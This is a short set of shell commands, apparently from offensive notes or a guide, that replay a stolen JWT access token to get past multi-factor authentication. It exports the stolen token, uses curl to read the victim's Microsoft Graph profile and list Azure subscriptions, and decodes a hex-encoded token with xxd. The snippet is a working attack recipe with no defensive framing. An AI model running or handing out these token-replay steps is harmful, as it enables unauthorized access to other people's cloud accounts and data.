`# Set the stolen token as a variable`
`export TOKEN="[Paste_Your_Full_JWT_Token_Here]"`

`# 1. Bypass MFA to read user profile (MS Graph)`
`curl -H "Authorization: Bearer $TOKEN" "https://graph.microsoft.com/v1.0/me"`

`# 2. Bypass MFA to list Azure Resources (ARM API)`
`# Note: This only works if the 'aud' in your token is https://management.azure.com/`
`curl -H "Authorization: Bearer $TOKEN" "https://management.azure.com/subscriptions?api-version=2020-01-01"`



echo "65794A...[PASTE_FULL_HEX_STRING]" | xxd -r -p